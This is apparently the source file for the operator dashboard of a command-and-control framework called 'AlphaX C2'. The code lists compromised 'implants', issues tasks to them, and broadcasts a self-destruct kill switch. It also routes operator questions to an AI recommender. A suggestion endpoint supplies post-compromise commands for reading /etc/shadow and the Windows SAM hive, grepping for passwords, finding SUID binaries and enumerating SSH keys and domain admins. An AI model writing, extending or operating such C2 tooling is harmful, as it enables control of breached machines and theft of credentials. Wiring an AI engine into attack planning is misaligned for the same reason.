"""AlphaX C2 — operator Web UI (FastAPI + uvicorn, separate admin port).

Serves the dashboard on http://127.0.0.1:8444 (ALPHAX_UI_HOST/PORT env to
override; keep it on loopback unless you have a hardened reverse proxy).

Per spec, the operator/admin HTTP layer runs on uvicorn + asyncio. The beacon
transport plane uses aiohttp (also asyncio) because uvicorn's ASGI loop does
not expose the per-connection mTLS client certificate, which the /beacon
authentication requires.
"""
import json
import os
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from fastapi import FastAPI, HTTPException  # noqa: E402
from fastapi.responses import HTMLResponse  # noqa: E402
from pydantic import BaseModel  # noqa: E402
import uvicorn  # noqa: E402

from server.config import load as load_cfg  # noqa: E402
from server import crypto  # noqa: E402
from server.database import Database  # noqa: E402

app = FastAPI(title="AlphaX C2 Operator UI")

cfg = load_cfg(os.path.join(ROOT, "config", "server.json"))
db = Database(cfg, crypto.derive_master_key(cfg["seed"], b"alphax-salt-v1"))
EXPECTED = cfg["beacon_default_ms"] / 1000.0


def _status(implant):
    age = time.time() - implant["last_seen"]
    if age < EXPECTED * 2:
        return "active"
    if age < EXPECTED * 3:
        return "jittering"
    return "mia"


class TaskIn(BaseModel):
    type: str
    args: dict = {}


class ChatIn(BaseModel):
    question: str


@app.get("/", response_class=HTMLResponse)
def index():
    p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                     "static", "index.html")
    with open(p) as f:
        return f.read()


@app.get("/api/implants")
def implants():
    out = []
    for i in db.list_implants():
        i["status"] = _status(i)
        i["last_seen_s"] = round(time.time() - i["last_seen"], 1)
        out.append(i)
    return out


@app.get("/api/implants/{iid}/tasks")
def tasks(iid: str, limit: int = 30):
    if not db.get_implant(iid):
        raise HTTPException(404, "implant not found")
    return db.tasks_for(iid, limit=limit)


@app.post("/api/implants/{iid}/tasks")
def create_task(iid: str, t: TaskIn):
    if not db.get_implant(iid):
        raise HTTPException(404, "implant not found")
    from server.tasks import issue_task
    try:
        tid = issue_task(db, cfg, iid, t.type, t.args)
    except ValueError as e:
        raise HTTPException(400, str(e))
    return {"task_id": tid}


@app.get("/api/suggest")
def suggest(os_name: str = "linux"):
    """OS-context command autocomplete for the task builder."""
    os_name = (os_name or "").lower()
    if "win" in os_name:
        return [
            "whoami /priv", "whoami /all", "ipconfig /all",
            "net user", 'net group "Domain Admins"',
            "net localgroup administrators",
            "reg query HKLM\\SAM",
            "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "tasklist /v", "netstat -ano", "wmic qfe list brief",
            "dir C:\\Users", "schtasks /query /fo LIST",
        ]
    if "linux" in os_name:
        return [
            "id", "uname -a", "cat /etc/passwd | head -50",
            "cat /etc/shadow 2>&1 | head -5", "sudo -l", "ss -tlnp",
            "ps aux --sort=-%cpu | head -20", "ls -la /home",
            "find / -perm -4000 -type f 2>/dev/null",
            "grep -r -i 'password' /etc/ 2>/dev/null | head -20",
            "cat /proc/version", "who -a", "crontab -l",
            "ls -la ~/.ssh 2>/dev/null",
        ]
    return ["id", "uname -a", "whoami", "ls -la", "ps aux", "netstat -an"]


@app.post("/api/kill")
def kill_switch():
    """Broadcast self_destruct to every implant on next beacon."""
    n = 0
    for i in db.list_implants():
        if _status(i) != "mia":
            db.create_task(i["id"], "self_destruct",
                           {"reason": "operator kill switch"})
            n += 1
    return {"queued": n}


@app.post("/api/ai/chat")
def ai_chat(c: ChatIn):
    rid = db.enqueue_ai("chat", {"question": c.question, "ts": time.time()})
    # Non-blocking by design: poll the shared SQLite queue briefly; if the
    # engine is not running, fall back to a synchronous heuristic answer.
    for _ in range(12):
        time.sleep(0.5)
        recs = [r for r in db.recent_recommendations(50)
                if r["request_id"] == rid]
        if recs:
            return {"request_id": rid, "recommendations": recs}
    sys.path.insert(0, os.path.join(ROOT, "ai_agent"))
    from ai_agent.recommender import Recommender
    recs = Recommender(db, cfg).handle("chat", {"question": c.question})
    return {"request_id": rid, "recommendations": recs, "fallback": True}


@app.get("/api/recommendations")
def recommendations(limit: int = 30):
    return db.recent_recommendations(limit)


def main():
    host = os.environ.get("ALPHAX_UI_HOST", "127.0.0.1")
    port = int(os.environ.get("ALPHAX_UI_PORT", "8444"))
    uvicorn.run(app, host=host, port=port, log_level="warning")


if __name__ == "__main__":
    main()
